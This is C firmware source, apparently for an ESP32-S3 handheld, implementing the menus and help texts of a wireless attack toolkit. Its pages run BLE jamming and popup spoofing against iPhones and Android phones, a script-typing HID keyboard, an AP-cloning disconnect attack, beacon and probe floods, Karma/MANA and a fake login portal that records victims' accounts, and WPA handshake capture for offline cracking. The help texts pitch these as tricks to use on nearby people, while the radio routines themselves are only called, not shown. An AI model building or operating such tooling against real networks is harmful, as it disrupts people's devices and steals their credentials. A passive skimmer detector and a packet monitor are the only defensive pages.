static void tb_ble_scan_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_ble_scan_stop();
    atk_statusf("SCAN STOPPED");
}

static void tb_build_ble_scan(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 72, 30, "SCAN", COL_ACCENT, tb_ble_scan_start_cb);
    tb_button(s_tool_body, 84, 56, 72, 30, "ACTIVE", COL_WARN, tb_ble_scan_active_cb);
    tb_button(s_tool_body, 160, 56, 72, 30, "STOP", COL_TEXT, tb_ble_scan_stop_cb);

    atk_rows_create(96, 34, 6, false);
}

static void tb_refresh_ble_scan(void)
{
    div_ble_dev_t list[6];
    /* 已按 RSSI 从强到弱排序：显示的是最近的 6 台，不是最早发现的 6 台 */
    int n = div_ble_scan_results(list, 6);
    int total = div_ble_scan_count();

    atk_statusf("%s%s dev:%d adv:%lu",
                div_ble_scan_running() ? "SCAN" : "STOP",
                div_ble_scan_is_active() ? "+" : "",
                total, (unsigned long)div_ble_adv_total());

    for (int i = 0; i < 6 && s_atk_rows[i]; i++) {
        if (i >= n) {
            lv_obj_add_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
            continue;
        }
        lv_obj_clear_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
        char line[32];
        if (list[i].name[0]) {
            snprintf(line, sizeof(line), "%s", list[i].name);
        } else if (list[i].company == 0x004C) {
            snprintf(line, sizeof(line), "Apple t%02X", list[i].apple_type);
        } else {
            /* 地址按 LSB 在前存的，倒过来打印才是正常顺序 */
            snprintf(line, sizeof(line), "%02X:%02X:%02X:%02X:%02X:%02X",
                     list[i].addr[5], list[i].addr[4], list[i].addr[3],
                     list[i].addr[2], list[i].addr[1], list[i].addr[0]);
        }
        lv_label_set_text(s_atk_l0[i], line);
        char info[16];
        snprintf(info, sizeof(info), "%d", list[i].rssi);
        lv_label_set_text(s_atk_l1[i], info);
    }
}

static void tb_ble_jam_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf(div_ble_jam_start() ? "JAMMING 20ms adv" : "BLE NOT AVAILABLE");
}

static void tb_build_ble_jam(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 84, 30, "START", COL_DANGER, tb_ble_jam_start_cb);
    tb_button(s_tool_body, 98, 56, 84, 30, "STOP", COL_TEXT, tb_stop_cb);
}

static void tb_refresh_ble_jam(void)
{
    atk_statusf("%s  adv:%lu", div_ble_jam_running() ? "JAMMING" : "STOP",
                (unsigned long)div_ble_adv_sent());
}

/* ---------------- BLE mouse（横屏触摸板） ---------------- */

static bool s_mouse_pad_open;
static bool s_mouse_auto_done;   /* 本次连接已经自动弹过触摸板 */

static void tb_mouse_move_cb(int8_t dx, int8_t dy)  { ble_hid_mouse_move(dx, dy); }
static void tb_mouse_click_cb(uint8_t b)            { ble_hid_mouse_click(b, 120); }
static void tb_mouse_wheel_cb(int8_t d)             { ble_hid_mouse_wheel(d); }

/* 触摸板上的 DISC：断链 + 停止广播 + 回到竖屏。
 * 停止广播很关键 —— 否则主机会立刻自动重连，触摸板又弹回来。 */
static void tb_mouse_disconnect_cb(void)
{
    s_mouse_pad_open = false;
    s_mouse_auto_done = false;
    ui_app_close_mouse();
    ble_hid_stop();
}

static const ui_mouse_cb_t s_mouse_cbs = {
    .move  = tb_mouse_move_cb,
    .click = tb_mouse_click_cb,
    .wheel = tb_mouse_wheel_cb,
    .disc  = tb_mouse_disconnect_cb,
};

static void tb_mouse_open_pad(void)
{
    s_mouse_pad_open = true;
    ui_app_open_mouse(&s_mouse_cbs);
}

static void tb_mouse_pad_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    tb_mouse_open_pad();
}

static void tb_mouse_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf(ble_hid_start() ? "PAIR 'BT Mouse' NOW" : "BLE NOT AVAILABLE");
}

static void tb_mouse_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    ble_hid_stop();
    s_mouse_pad_open = false;
    s_mouse_auto_done = false;
    atk_statusf("STOPPED");
}

static void tb_build_ble_mouse(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 68, 30, "START", COL_ACCENT, tb_mouse_start_cb);
    tb_button(s_tool_body, 82, 56, 68, 30, "STOP", COL_TEXT, tb_mouse_stop_cb);
    tb_button(s_tool_body, 156, 56, 76, 30, "PAD", COL_DANGER, tb_mouse_pad_cb);

    s_mouse_pad_open = false;
    s_mouse_auto_done = false;
}

static void tb_refresh_ble_mouse(void)
{
    /* 用户按了触摸板上的 X */
    if (s_mouse_pad_open && !ui_app_mouse_active()) {
        s_mouse_pad_open = false;
    }

    if (!ble_hid_connected()) {
        s_mouse_auto_done = false;
        if (s_mouse_pad_open) {
            s_mouse_pad_open = false;
            ui_app_close_mouse();
        }
        atk_statusf("%s", ble_hid_status());
        return;
    }

    /* 连上后自动弹一次触摸板；用户关掉就不再烦他，等下次重连 */
    if (!s_mouse_auto_done) {
        s_mouse_auto_done = true;
        tb_mouse_open_pad();
    }
    atk_statusf("CONNECTED  drag / tap");
}

/* spoof: 每种载荷一个按钮，点了就起对应的轮播 */
static void tb_spoof_kind_cb(lv_event_t *e)
{
    div_spoof_kind_t kind = (div_spoof_kind_t)(intptr_t)lv_event_get_user_data(e);
    if (!div_ble_spoof_start(kind)) {
        atk_statusf("BLE NOT AVAILABLE");
        return;
    }

    switch (kind) {
    case DIV_SPOOF_NEARBY:   atk_statusf("NEARBY ACT rotating"); break;
    case DIV_SPOOF_FASTPAIR: atk_statusf("FAST PAIR rotating");  break;
    case DIV_SPOOF_AIRTAG:   atk_statusf("FIND MY (static)");    break;
    default:                 atk_statusf("SOUR APPLE rotating"); break;
    }
}

static void tb_build_ble_spoof(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    /* 竖排整行：三个 70px 的按钮塞 8 个字符太挤，
     * 改成 224px 整行，标签里直接写清平台，点起来也宽松。
     * 行高和间距都压紧一点，保证三个按钮 + STOP + 说明框
     * 全部落在可视区内，不用滚动就能看到。 */
    tb_button_tagged(s_tool_body, 8, 54, SCR_W - 16, 32, "SOUR APPLE  -  iOS",
                     COL_DANGER, tb_spoof_kind_cb,
                     (void *)(intptr_t)DIV_SPOOF_SOUR_APPLE);
    tb_button_tagged(s_tool_body, 8, 88, SCR_W - 16, 32, "NEARBY ACTION  -  iOS",
                     COL_DANGER, tb_spoof_kind_cb,
                     (void *)(intptr_t)DIV_SPOOF_NEARBY);
    tb_button_tagged(s_tool_body, 8, 122, SCR_W - 16, 32, "FAST PAIR  -  Android",
                     COL_DANGER, tb_spoof_kind_cb,
                     (void *)(intptr_t)DIV_SPOOF_FASTPAIR);

    tb_button(s_tool_body, 8, 160, 100, 28, "STOP", COL_TEXT, tb_stop_cb);
}

static void tb_refresh_ble_spoof(void)
{
    atk_statusf("%s  new:%lu  adv:%lu",
                div_ble_spoof_running() ? "SPOOFING" : "STOP",
                (unsigned long)div_ble_spoof_bursts(),
                (unsigned long)div_ble_adv_sent());
}

/* skimmer detector: passive scan + heuristic count */
static void tb_build_ble_skim(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 84, 30, "SCAN", COL_ACCENT, tb_ble_scan_start_cb);
    tb_button(s_tool_body, 98, 56, 84, 30, "STOP", COL_TEXT, tb_ble_scan_stop_cb);

    atk_rows_create(96, 34, 6, false);
}

static void tb_refresh_ble_skim(void)
{
    /* 取全部设备：只取 6 个的话，嫌疑设备排在后面就永远显示不出来，
     * 而状态行的 suspect 又是按全部设备算的，两边会对不上。 */
    static div_ble_dev_t list[24];
    int n = div_ble_scan_results(list, 24);
    int hit = div_ble_skimmers();

    atk_statusf("%s  suspect:%d/%d",
                div_ble_scan_running() ? "SCANNING" : "STOP", hit, n);

    int row = 0;
    for (int i = 0; i < n && row < 6; i++) {
        if (!div_ble_is_skimmer(&list[i])) continue;
        if (s_atk_rows[row] == NULL) break;

        lv_obj_clear_flag(s_atk_rows[row], LV_OBJ_FLAG_HIDDEN);

        char line[32];
        if (list[i].name[0] != '\0') {
            snprintf(line, sizeof(line), "%.18s", list[i].name);
        } else {
            /* 地址是 LSB 在前存的，倒过来打印才是正常显示顺序 */
            snprintf(line, sizeof(line), "%02X:%02X:%02X:%02X",
                     list[i].addr[5], list[i].addr[4],
                     list[i].addr[3], list[i].addr[2]);
        }
        lv_label_set_text(s_atk_l0[row], line);

        char info[16];
        snprintf(info, sizeof(info), "%d dBm", list[i].rssi);
        lv_label_set_text(s_atk_l1[row], info);

        row++;
    }

    for (; row < 6 && s_atk_rows[row]; row++) {
        lv_obj_add_flag(s_atk_rows[row], LV_OBJ_FLAG_HIDDEN);
    }
}

/* ducky: HID keyboard that types a script */
static void tb_ducky_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_store_init();
    atk_statusf(ble_hid_start() ? "PAIR 'BT Keyboard' NOW" : "BLE NOT AVAILABLE");
}

static void tb_ducky_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    ble_hid_stop();
    atk_statusf("STOPPED");
}

/* ── 配对成功后复用对讲机那套横屏键盘 ──
 *
 * 不再自己搭一套：直接调 app_ui 的 ui_app_open_hid_keys()，
 * 它把每次按键原样回调过来，这里翻成 HID 报告发给主机。
 * 好处是键盘外观、触摸校准、横屏切换全都和主界面一致。 */
static bool s_ducky_keys_open;
static bool s_ducky_manual;    /* 用户自己按开的，断开时不要自动收走 */
static int  s_ducky_lost;      /* 连续几次刷新判定为断开 */
static bool s_ducky_ctrl;      /* 下一键是否带 Ctrl */

static void tb_ducky_hid_key(const char *txt);

/* 键盘屏上的"断开"：主动断链 + 停止广播 + 回到竖屏工具页。
 * 停止广播很关键 —— 否则 Windows 会立刻自动重连，键盘又弹回来。 */
static void tb_ducky_disconnect(void)
{
    s_ducky_manual = false;
    s_ducky_lost = 0;
    s_ducky_keys_open = false;

    ui_app_close_typing();
    ble_hid_stop();
}

static void tb_ducky_open_keys(void)
{
    if (s_ducky_keys_open) return;
    s_ducky_keys_open = true;
    s_ducky_ctrl = false;
    ui_app_open_hid_keys(tb_ducky_hid_key, tb_ducky_disconnect);
}

/* 手动入口：任何时候都能把键盘屏调出来，没连上也能先打开 */
static void tb_ducky_open_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    s_ducky_manual = true;
    tb_ducky_open_keys();
}

static void tb_ducky_hid_key(const char *txt)
{
    if (txt == NULL) return;

    /* 左下角的 Ctrl：点一下预备，下一键带上 Ctrl，然后自动解除 */
    if (strcmp(txt, "Ctrl") == 0) {
        s_ducky_ctrl = !s_ducky_ctrl;
        ui_app_set_hid_ctrl_armed(s_ducky_ctrl);
        return;
    }

    uint8_t extra = s_ducky_ctrl ? 0x01 : 0;   /* 0x01 = 左 Ctrl */
    if (s_ducky_ctrl) {
        s_ducky_ctrl = false;
        ui_app_set_hid_ctrl_armed(false);
    }

    /* 单字符直接打；其余是功能键，映射到 HID usage code
     * （方向键那组是 0x4F..0x52，退格 0x2A，回车 0x28） */
    if (txt[1] == '\0') { ble_hid_type_char_mod(txt[0], extra); return; }

    if (strcmp(txt, LV_SYMBOL_BACKSPACE) == 0)      ble_hid_send_key(extra, 0x2A);
    else if (strcmp(txt, LV_SYMBOL_NEW_LINE) == 0)  ble_hid_send_key(extra, 0x28);
    else if (strcmp(txt, LV_SYMBOL_OK) == 0)        ble_hid_send_key(extra, 0x28);
    else if (strcmp(txt, LV_SYMBOL_LEFT) == 0)      ble_hid_send_key(extra, 0x50);
    else if (strcmp(txt, LV_SYMBOL_RIGHT) == 0)     ble_hid_send_key(extra, 0x4F);
    else if (strcmp(txt, LV_SYMBOL_UP) == 0)        ble_hid_send_key(extra, 0x52);
    else if (strcmp(txt, LV_SYMBOL_DOWN) == 0)      ble_hid_send_key(extra, 0x51);
    /* "ABC" / "abc" / "1#" 是布局切换键，长度不为 1，忽略 */
}

static void tb_ducky_forget_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    /* 先断开再清 —— 对端还握着旧密钥的话，连接会卡在"正在连接" */
    ble_hid_stop();
    ble_hid_clear_bonds();
    atk_statusf("BONDS CLEARED");
}

static void tb_build_ble_ducky(void)
{
    s_atk_status = tb_label(s_tool_body, "IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 108, 30, "START HID", COL_DANGER, tb_ducky_start_cb);
    tb_button(s_tool_body, 124, 56, 108, 30, "STOP", COL_TEXT, tb_ducky_stop_cb);
    tb_button(s_tool_body, 8, 92, 108, 28, "KEYBOARD", COL_ACCENT, tb_ducky_open_cb);
    tb_button(s_tool_body, 124, 92, 108, 28, "FORGET", COL_WARN, tb_ducky_forget_cb);
}

static void tb_refresh_ble_ducky(void)
{
    /* 用户按 X 关掉了键盘屏 —— 让状态跟实际一致，别以为还开着 */
    if (s_ducky_keys_open && !ui_app_typing_active()) {
        s_ducky_keys_open = false;
        s_ducky_manual = false;
        s_ducky_lost = 0;
    }

    if (ble_hid_connected()) {
        s_ducky_lost = 0;
        if (!s_ducky_keys_open) {
            tb_ducky_open_keys();          /* 自动弹出 */
        }
        return;                 /* 横屏键盘开着时别去更新竖屏状态行 */
    }

    if (s_ducky_keys_open) {
        /* 用户自己打开的，就让它一直留着 */
        if (s_ducky_manual) return;

        /* 断开时要连续几次确认才收走。
         * 不然信号一抖，横竖屏来回切，屏幕上就是"抽搐"。 */
        if (++s_ducky_lost < 3) return;

        s_ducky_keys_open = false;
        s_ducky_lost = 0;
        ui_app_close_typing();
    }

    atk_statusf("%s  scripts:%d", ble_hid_status(), ble_hid_script_count());
}

/* ---------------- storage ---------------- */

static const char *tb_tool_name(tb_screen_id_t id)
{
    switch (id) {
    case TB_DEAUTH:  return "CLONE AP";
    case TB_CLIENTS: return "CLIENTS";
    case TB_BEACON:  return "BEACON";
    case TB_PROBE:   return "PROBE";
    case TB_MON:     return "MONITOR";
    case TB_HIDDEN:  return "HIDDEN AP";
    case TB_KARMA:   return "KARMA";
    case TB_PORTAL:  return "PORTAL";
    case TB_CSA:     return "CSA KICK";
    case TB_CAPTURE: return "WPA CAP";
    case TB_BLE_SCAN:  return "BLE SCAN";
    case TB_BLE_JAM:   return "BLE JAM";
    case TB_BLE_MOUSE: return "BLE MOUSE";
    case TB_BLE_SPOOF: return "BLE SPOOF";
    case TB_BLE_SKIM:  return "SKIMMER";
    case TB_BLE_DUCKY: return "BLE DUCKY";
    case TB_HELP:      return "HELP";
    default:         return "TOOLS";
    }
}

/* BLE 与 Wi-Fi 在 ESP32-S3 上装不进同一块内部 RAM，工具箱里按页面互斥取用。 */
static bool tb_is_ble_page(tb_screen_id_t id)
{
    return id == TB_BLE_SCAN || id == TB_BLE_JAM || id == TB_BLE_MOUSE ||
           id == TB_BLE_SPOOF || id == TB_BLE_SKIM || id == TB_BLE_DUCKY;
}

/* ───────── 每个工具页底部的可滚动说明 ─────────
 *
 * 写作原则：说人话。
 * - 不写协议名和字段名（BSSID / EAPOL / PMKID / radiotap）
 * - 先说"这东西是干什么的"，再说怎么用，最后说可能出什么岔子
 * - 每段不超过三行，屏幕小，长了没人看 */
static const char *tb_desc_text(tb_screen_id_t id)
{
    switch (id) {
    case TB_MON:
        return "Just listens. It never sends anything.\n\n"
               "It counts every Wi-Fi packet it can hear nearby, and "
               "keeps the last 192 of them. SAVE writes those to a "
               "file you can open on a PC.\n\n"
               "Watch the DEAUTH line. If it suddenly jumps, somebody "
               "close by is kicking devices off a network.";
    case TB_CLIENTS:
        return "Shows which devices are using one Wi-Fi network.\n\n"
               "Press SCAN, pick a network, then FIND. It listens for "
               "3 seconds and lists what it heard.\n\n"
               "Sorted by signal, closest first. A * after an address "
               "means that phone is only searching, not really "
               "connected, so do not count it as a device.";
    case TB_BLE_SCAN:
        return "Lists the Bluetooth devices around you.\n\n"
               "Each device repeats itself many times, so the packet "
               "count is always much bigger than the device count.\n\n"
               "SCAN is silent. ACTIVE also asks devices for their "
               "name, so more of them show a name instead of a bare "
               "address.\n\n"
               "Devices that walk away drop off after 30 seconds.";
    case TB_BLE_SKIM:
        return "Card skimmers, the fake card slots on cash machines "
               "and fuel pumps, usually talk to a phone over "
               "Bluetooth.\n\n"
               "The chips inside are cheap modules left on their "
               "factory name: HM-10, JDY-08, CC2541 and similar.\n\n"
               "This looks for those names. If one turns up right next "
               "to a card reader, be careful.\n\n"
               "0 suspects is the normal result.";
    case TB_CAPTURE:
        return "Records the moment a phone joins a Wi-Fi network.\n\n"
               "The saved file goes to a PC, where a program can try "
               "to guess that network's password offline.\n\n"
               "This device does not guess anything itself, and a long "
               "random password will never be found.\n\n"
               "A join only happens when it happens, so it may sit "
               "there doing nothing for a long time.";
    case TB_DEAUTH:
        return "The strongest trick in this kit.\n\n"
               "It broadcasts a fake copy of a real network: same "
               "name, same ID. Phones nearby see two networks "
               "claiming to be the same thing, get confused, and drop "
               "the connection.\n\n"
               "Press SCAN first, then pick the network you want.";
    case TB_BEACON:
        return "Fills the Wi-Fi list with fake names.\n\n"
               "Each fake network gets its own ID, so phones think "
               "they are separate real routers.\n\n"
               "You choose how many and how fast. Nearby phones will "
               "scroll through them over and over.";
    case TB_PROBE:
        return "Pretends to be many phones looking for the networks "
               "around you.\n\n"
               "Routers, trackers and Wi-Fi people-counters see a "
               "crowd of devices that is not really there.\n\n"
               "It borrows the names of real nearby networks, so "
               "press SCAN first.";
    case TB_HIDDEN:
        return "A hidden network still has to tell phones its name "
               "when they reconnect.\n\n"
               "This broadcasts an empty name using the hidden "
               "network's ID, so phones reconnect and give the real "
               "name away.\n\n"
               "Needs at least one device willing to reconnect. If "
               "nobody is around, nothing happens.";
    case TB_KARMA:
        return "Phones constantly ask out loud: my network here?\n\n"
               "This listens to those questions, learns the names, "
               "and answers yes, I am right here.\n\n"
               "The phone then connects to you instead of the real "
               "network. Tap a learned name to open a fake login page "
               "for it.\n\n"
               "p = questions heard, s = names learned, tx = replies "
               "sent.";
    case TB_PORTAL:
        return "A fake free Wi-Fi login page.\n\n"
               "Whoever connects gets a page that looks like the "
               "venue's own, and types their account into it. You see "
               "what they typed right here.\n\n"
               "It is the oldest trick there is, and it still works "
               "because the page looks right.";
    case TB_CSA:
        return "Tells older phones the network moved to another "
               "channel.\n\n"
               "They follow, lose the real network, come back, and get "
               "pushed away again.\n\n"
               "Modern phones ignore this completely. On new devices "
               "expect it to do nothing at all.";
    case TB_BLE_JAM:
        return "Fills the Bluetooth air with garbage.\n\n"
               "Bluetooth headphones, watches and beacons nearby will "
               "stutter, cut out, or drop.\n\n"
               "It hits everything in the room, including your own "
               "gear. Keep it short.";
    case TB_BLE_MOUSE:
        return "Turns this screen into a Bluetooth mouse.\n\n"
               "Pair it from a PC, then press PAD: the screen flips to a "
               "landscape touchpad.\n\n"
               "Drag to move the cursor. A short tap is a left click. The "
               "buttons on the right are left, right and scroll.\n\n"
               "The keyboard and the mouse cannot be used at the same "
               "time. Switching between those two pages restarts Bluetooth, "
               "so the PC will drop and reconnect.";
    case TB_BLE_SPOOF:
        return "Makes phones nearby pop up fake dialogs.\n\n"
               "Every 400 ms it changes identity, so the phone thinks "
               "each one is a new device.\n\n"
               "SOUR APPLE and NEARBY make iPhones show pairing or "
               "setup sheets. FAST PAIR does the same to Android.\n\n"
               "Phones limit how often they show these, so a few "
               "appear and then it goes quiet. That is the phone, not "
               "a fault.";
    case TB_BLE_DUCKY:
        return "Turns this screen into a Bluetooth keyboard.\n\n"
               "Pair it from a PC, then type on this screen and the "
               "text appears on the PC.\n\n"
               "KEYBOARD opens the keys at any time. Ctrl works once, "
               "on the next key you press.\n\n"
               "If the PC gets stuck on connecting, press FORGET here "
               "and remove the device on the PC too.";
    default:
        return NULL;
    }
}

/* 原版技术说明：保留下来给想看细节的人。
 * 放在白话说明下面，用更暗的颜色和更小的行距，视觉上是"附录"。 */
static const char *tb_desc_tech(tb_screen_id_t id)
{
    switch (id) {
    case TB_MON:
        return "Counts every 2.4G frame by type and keeps the last "
               "192 in RAM. SAVE PCAP writes a radiotap pcap with "
               "channel and RSSI, so Wireshark shows where each "
               "frame came from.\n\n"
               "Watch the DEAUTH row: a sudden jump means somebody "
               "is attacking the network you are watching.";
    case TB_CLIENTS:
        return "Locks the radio to the target AP channel and reads "
               "the client MAC out of every frame whose address 1 "
               "or address 2 is the AP (both traffic directions).\n\n"
               "List is sorted by signal, 6 nearest shown. A '*' "
               "means a randomised MAC, i.e. a phone scanning, not "
               "a real client.\n\n"
               "SCAN right here picks the AP. No packets are sent.";
    case TB_BLE_SCAN:
        return "NimBLE discovery on channels 37/38/39. SCAN is "
               "passive and invisible; ACTIVE also sends scan "
               "requests so devices that only put their name in the "
               "scan response become readable.\n\n"
               "List is sorted by signal strength, and devices that "
               "stop appearing for 30s drop out. Apple devices show "
               "as 'Apple tXX' where XX is the advertisement type.";
    case TB_BLE_SKIM:
        return "Real card skimmers are usually BLE serial modules "
               "left on their factory name: HM-10, JDY-08, CC2541, "
               "BT05 and friends.\n\n"
               "Only BLE modules are matched. HC-05/HC-06 are "
               "classic Bluetooth and cannot be seen by a BLE scan. "
               "Nothing is transmitted.\n\n"
               "suspect:0 is the normal result.";
    case TB_CAPTURE:
        return "Sniffs EAPOL frames only. Nothing is transmitted.\n\n"
               "M1 gives you the PMKID, M2 gives MIC and nonce. "
               "SAVE writes hashcat 22000 lines to "
               "/spiffs/captures/.\n\n"
               "A handshake only happens when a device really "
               "joins, so expect it to take a while.";
    case TB_DEAUTH:
        return "Broadcasts beacons using the target AP's exact BSSID "
               "and SSID. The client sees two contradictory AP "
               "identities and drops the link.\n\n"
               "This path carries no encrypted frames, so WPA2/WPA3 "
               "and PMF do not help the victim.\n\n"
               "Deauth frames are blocked by the driver, this is the "
               "replacement.";
    case TB_BEACON:
        return "Decoy SSIDs, each with its own BSSID so they look "
               "like separate real APs. Channels 1-13 are swept "
               "every 100 ms.\n\n"
               "Phones nearby will list them over and over.";
    case TB_PROBE:
        return "Pretends to be many clients searching for the decoy "
               "SSIDs.\n\n"
               "Probe requests are client-identity frames, so they "
               "must go out on the STA interface. Sending them on the "
               "AP interface is rejected by the driver.\n\n"
               "With a real AP list selected it probes those names "
               "instead of a fixed prefix.";
    case TB_HIDDEN:
        return "Finds APs whose beacon carries a zero-length SSID, "
               "then broadcasts empty-SSID beacons with that BSSID to "
               "lure clients into rejoining.\n\n"
               "The client's association request contains the real "
               "SSID in plain text, which is where we read it.\n\n"
               "Needs at least one client willing to reconnect.";
    case TB_KARMA:
        return "Passive part records probe requests and keeps the "
               "SSIDs a phone has saved.\n\n"
               "MANA part replies to each probe with a probe response "
               "carrying that SSID, so the device thinks its network "
               "is right there.\n\n"
               "p is probes seen, s is SSIDs learned, tx is replies "
               "sent. tx should follow p.";
    case TB_PORTAL:
        return "Starts an open AP, hijacks DNS so every name resolves "
               "to 192.168.4.1, and serves a login page.\n\n"
               "OS connectivity probes get a 302 redirect, which is "
               "what makes the browser sheet pop up by itself.\n\n"
               "Submissions land in /spiffs/captures/portal.txt.";
    case TB_CSA:
        return "Forged beacons clone the target BSSID and carry a CSA "
               "element with a 3-2-1-0 countdown. Beacon to action-frame "
               "ratio is 4:1, because broadcast action frames are dropped "
               "by most stacks.\n\n"
               "Beacons are never encrypted, so this keeps working against "
               "clients running PMF, where deauth is blocked.\n\n"
               "It interferes, it does not disconnect permanently.";
    case TB_BLE_JAM:
        return "Floods channels 37/38/39 every 20 ms, the fastest "
               "legacy advertising interval BLE allows.\n\n"
               "The ESP32-S3 controller refuses extended advertising "
               "data at every payload size, so this path is capped at "
               "roughly 2.6% duty cycle on this hardware.";
    case TB_BLE_MOUSE:
        return "HID over GATT mouse on the same service skeleton as the "
               "keyboard. Report map: 3 button bits + 5 padding bits, then "
               "X, Y and wheel as relative int8.\n\n"
               "Profile is chosen before the NimBLE host syncs, because the "
               "GATT table is locked at that point. Switching profile tears "
               "the host down and rebuilds it.\n\n"
               "Touchpad sends the delta from lv_indev_get_vect(), scaled 2x, "
               "clamped to +/-127.";
    case TB_BLE_SPOOF:
        return "Rotates the advert every 400 ms and gives each burst a "
               "new random MAC, so a phone treats every one as another "
               "device.\n\n"
               "SOUR APPLE and NEARBY target iOS. FAST PAIR targets "
               "Android.\n\n"
               "Both platforms rate-limit these popups, so a handful "
               "appear and then it goes quiet for a while. That is the "
               "OS, not the device.";
    case TB_BLE_DUCKY:
        return "Presents a HID over GATT keyboard called BT Keyboard. "
               "Uses bonding with LTK/IRK exchange, because Windows "
               "refuses an unbonded HID device.\n\n"
               "Script lives in /spiffs/ducky/default.txt. DELAY ms "
               "waits, STRING types, ENTER and GUI r send keys. "
               "Without that file no script runs.";
    default:
        return NULL;
    }
}

/* 在页面内容下方追加说明，并开启纵向滚动。
 * 上半是白话说明，下半是原版技术说明，放在一个内容自适应高度的容器里。
 * 不加任何框线和底色。 */
static void tb_add_desc(tb_screen_id_t id)
{
    const char *plain = tb_desc_text(id);
    const char *tech  = tb_desc_tech(id);
    if ((plain == NULL && tech == NULL) || s_tool_body == NULL) return;

    /* 高度随内容走（LV_SIZE_CONTENT），这样白话多长都不会压到技术说明 */
    lv_obj_t *col = lv_obj_create(s_tool_body);
    lv_obj_remove_style_all(col);
    lv_obj_set_pos(col, 8, 298);
    lv_obj_set_width(col, SCR_W - 16);
    lv_obj_set_height(col, LV_SIZE_CONTENT);
    lv_obj_set_flex_flow(col, LV_FLEX_FLOW_COLUMN);
    lv_obj_set_style_pad_row(col, 10, 0);
    lv_obj_set_style_pad_bottom(col, 24, 0);
    lv_obj_clear_flag(col, LV_OBJ_FLAG_SCROLLABLE);

    if (plain != NULL) {
        lv_obj_t *l = tb_label(col, plain, COL_TEXT, f_small);
        lv_obj_set_width(l, SCR_W - 20);
        lv_label_set_long_mode(l, LV_LABEL_LONG_WRAP);
        lv_obj_set_style_text_line_space(l, 3, 0);
    }

    if (tech != NULL) {
        lv_obj_t *h = tb_label(col, "TECHNICAL", COL_ACCENT, f_small);
        lv_obj_set_style_text_letter_space(h, 2, 0);

        lv_obj_t *t = tb_label(col, tech, COL_MUTED, f_small);
        lv_obj_set_width(t, SCR_W - 20);
        lv_label_set_long_mode(t, LV_LABEL_LONG_WRAP);
        lv_obj_set_style_text_line_space(t, 2, 0);
    }

    lv_obj_add_flag(s_tool_body, LV_OBJ_FLAG_SCROLLABLE);
    lv_obj_set_scroll_dir(s_tool_body, LV_DIR_VER);
    lv_obj_set_scrollbar_mode(s_tool_body, LV_SCROLLBAR_MODE_AUTO);
}

static void tb_open_tool(tb_screen_id_t id)
{
    /* 横屏键盘如果还开着，先关掉恢复竖屏，否则整个界面会歪着 */
    if (s_ducky_keys_open) {
        s_ducky_keys_open = false;
        s_ducky_manual = false;
        s_ducky_lost = 0;
        ui_app_close_typing();
    }
    /* 触摸板同理 */
    if (s_mouse_pad_open) {
        s_mouse_pad_open = false;
        s_mouse_auto_done = false;
        ui_app_close_mouse();
    }

    /* 键盘页和鼠标页共用同一套 HID 服务，profile 必须在 NimBLE host sync
     * 之前定死。所以跨这两个页面时要先把蓝牙栈拆掉，下一次 start 才会
     * 按新的 profile 注册服务。页面内部操作不受影响，不会来回重启。 */
    if (id == TB_BLE_DUCKY || id == TB_BLE_MOUSE) {
        ble_hid_mode_t want = (id == TB_BLE_MOUSE) ? BLE_HID_MODE_MOUSE
                                                   : BLE_HID_MODE_KEYBOARD;
        if (ble_hid_mode() != want) {
            app_mode_toolkit_radio(false);
            ble_hid_set_mode(want);
        }
    }

    /* 先拿到这个页面需要的射频，再建界面：BLE 页面会先把 Wi-Fi 驱动放掉。 */
    bool need_ble = tb_is_ble_page(id);
    if (!app_mode_toolkit_radio(need_ble)) {
        ESP_LOGE(TAG, "%s page: radio unavailable",
                 need_ble ? "BLE" : "WiFi");
    }

    if (s_tool == NULL) {
        /* body first, header second: the header stays on top and survives
         * lv_obj_clean(s_tool_body) on every tool switch */
        s_tool = tb_screen(COL_BG);
        s_tool_body = tb_box(s_tool, 0, 0, SCR_W, UI_USABLE_H, 0, COL_BG, LV_OPA_COVER, COL_BG, 0);
        s_tool_title = tb_header(s_tool, "", tb_tool_back_cb);
    } else {
        /* drop widget pointers before wiping the container */
        s_atk_status = NULL;
        s_portal_info = NULL;
        s_portal_cap_n = NULL;
        for (int i = 0; i < PORTAL_ROWS; i++) s_portal_rows[i] = NULL;
        s_flood_n_lbl = NULL;
        s_flood_pps_lbl = NULL;
        s_flood_ch_lbl = NULL;
        s_flood_pfx_lbl = NULL;
        s_flood_live_lbl = NULL;
        lv_obj_clean(s_tool_body);
    }

    s_cur = id;
    lv_label_set_text(s_tool_title, tb_tool_name(id));

    switch (id) {
    case TB_DEAUTH:  tb_build_deauth();        break;
    case TB_CLIENTS: tb_build_clients();       break;
    case TB_BEACON:  tb_flood_build(true);     break;
    case TB_PROBE:   tb_flood_build(false);    break;
    case TB_MON:     tb_build_mon();           break;
    case TB_HIDDEN:  tb_build_hidden();        break;
    case TB_KARMA:   tb_build_karma();         break;
    case TB_PORTAL:  tb_build_portal();        break;
    case TB_CSA:     tb_build_csa();           break;
    case TB_CAPTURE: tb_build_capture();       break;
